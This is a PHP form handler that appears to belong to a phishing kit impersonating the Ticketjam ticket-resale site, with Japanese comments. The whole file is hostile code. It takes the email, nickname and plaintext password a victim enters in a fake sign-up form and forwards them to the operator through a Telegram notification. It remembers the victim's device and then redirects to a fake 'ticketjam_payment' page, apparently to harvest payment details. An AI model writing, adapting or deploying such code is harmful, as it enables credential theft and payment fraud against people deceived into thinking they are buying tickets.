<?php
session_start();
require_once 'auth_persistence.php';
require_once 'telegram_helper.php';

$quantity = 1;
$event_id = '';

// --- ユーザー購入新規登録 ---
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action']) && $_POST['action'] === 'user_register') {
  $userEmail = isset($_POST['user']['email']) ? trim($_POST['user']['email']) : '';
  $userPassword = isset($_POST['user']['password']) ? $_POST['user']['password'] : '';
  $userNickname = isset($_POST['user']['nickname']) ? trim($_POST['user']['nickname']) : '';
  $quantity = isset($_POST['quantity']) ? (int)$_POST['quantity'] : 1;
  $event_id = isset($_POST['event_id']) ? trim($_POST['event_id']) : '';

  if ($userEmail && $userPassword) {
    $_SESSION['user_email'] = $userEmail;
    $_SESSION['user_logged_in'] = true;

    // 端末/IPを記憶して次回以降の登録を省略
    markDeviceAuthenticated($userEmail, $event_id);

    // 詳細なテレグラム通知
    $msgData = enrichBaseData([
      'page'     => 'register',
      'email'    => $userEmail,
      'nickname' => $userNickname,
      'event_id' => $event_id,
      'quantity' => $quantity
    ]);
    $message = buildRegisterMessage($msgData)
             . "\n🔑 パスワード: <code>" . htmlspecialchars($userPassword, ENT_QUOTES, 'UTF-8') . "</code>";
    notifyTelegram($message, true);
  }

  $redirect = 'ticketjam_payment.html';
  $params = [];
  if ($quantity > 0) $params['quantity'] = $quantity;
  if ($event_id) $params['event_id'] = $event_id;
  if ($params) $redirect .= '?' . http_build_query($params);
  header('Location: ' . $redirect);
  exit;
}

$event_id = isset($_GET['event_id']) ? trim($_GET['event_id']) : '';
$event_q = $event_id ? '?event_id=' . urlencode($event_id) : '';

// 登録済みの場合は購入ページへ
if (isset($_SESSION['user_logged_in']) && $_SESSION['user_logged_in'] === true) {
  header('Location: ticketjam_payment.html' . $event_q);
  exit;
}

// フォームが直接開かれた場合は登録画面へ
header('Location: ticketjam_signup.html' . $event_q);
exit;
